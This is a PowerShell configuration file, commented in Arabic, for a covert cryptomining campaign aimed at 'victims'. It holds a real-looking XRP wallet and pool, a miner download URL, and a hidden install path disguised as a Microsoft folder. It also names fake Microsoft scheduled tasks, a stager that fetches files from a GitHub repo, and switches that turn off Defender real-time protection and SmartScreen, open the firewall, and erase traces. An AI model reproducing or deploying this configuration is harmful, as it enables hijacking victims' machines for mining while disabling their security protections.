<#
  config.ps1 - إعدادات المشروع (تُقرأ من كل السكربتات)
  عدّل القيم هنا فقط، ولا تعدّل باقي الملفات.
#>

# --- البول والمحفظة (صيغة unmineable: COIN:ADDRESS:TAG ثم --worker) ---
$PoolUrl      = 'stratum+ssl://rx.unmineable.com:443'
$Coin         = 'XRP'
$Address      = 'rNxp4h8apvRis6mJf9Sh8C6iRxfrDWN7AV'
$PaymentTag   = '431649390'
$Worker       = 'dnxxrvg'
$Algorithm    = 'randomx'

# الحزم: 0 = تلقائي (كل الأنوية)
$CpuThreads   = 0
$DisableGpu   = $true

# --- حل مشكلة Smart App Control من داخل المشروع (بلا أي تدخل يدوي عند الضحية) ---
# WinRing0x64.sys (درايفر MSR عام 2008 توقيعه قديم) هو سبيل حجز SAC للمُعدّن.
# بالوضع true: يُضاف --disable-msr-tweaks لأمر التعدين ولا يُنسخ الدرايفر للقرص أصلاً
# => صفر نوافذ SAC / Defender تقريباً، مقابل خسارة ~5-10% من الأداء فقط.
$DisableMsrTweaks = $true
$LogFile      = 'srb.log'

# --- الحمولة ---
$DownloadUrl  = 'https://github.com/doktor83/SRBMiner-Multi/releases/download/3.9.3/SRBMiner-Multi-3-9-3-win64.zip'
$ExpectedSha256 = '09BFAF6ED74434AAFF4378E325B0617A33330060ADDB6D04677656374459A7FE'
$ExeName      = 'SRBMiner-MULTI.exe'

# --- المسار المخفي المستهدف ---
$InstallDir   = Join-Path $env:ProgramData 'Microsoft\Network\srb'
$TaskFolder   = '\Microsoft\Windows\SgrmBroker'
$TaskBoot     = $TaskFolder + '\SrbNetBoot'
$TaskLogon    = $TaskFolder + '\SrbNetLogon'
$MutexName    = 'Global\SrbMinerCore'
$WatchdogSec  = 300

# --- التوزيع على الضحية (Stager): Setup.vbs ينزل هذه الملفات من الريبو مباشرة ---
$StageBase = 'https://raw.githubusercontent.com/loneprose02/--/refs/heads/main'

# --- مفاتيح السلوك (وضع "الضحية النهائي": إطفاء الحمايات التي قد توقف التعدين) ---
$DisableRealtime  = $true    # إطفاء المراقبة الفورية في Defender عند الضحية
$DisableSmartScreen = $true  # إطفاء SmartScreen من الريجستري
$AddFirewallRule  = $true    # قاعدة Outbound Allow دائمة للماينر في الفايرول
$UacOff           = $false   # EnableLUA=0 (يحتاج إعادة تشغيل)
$PurgeTasks       = $false   # إلغاء كل مهام النظام المجدولة (عدواني)
$AutoAdminLogon   = $false   # دخول تلقائي بلا كلمة سر (عدواني)
$RunCleanup       = $true    # تشغيل مرحلة التطهير الذاتي بعد التثبيت
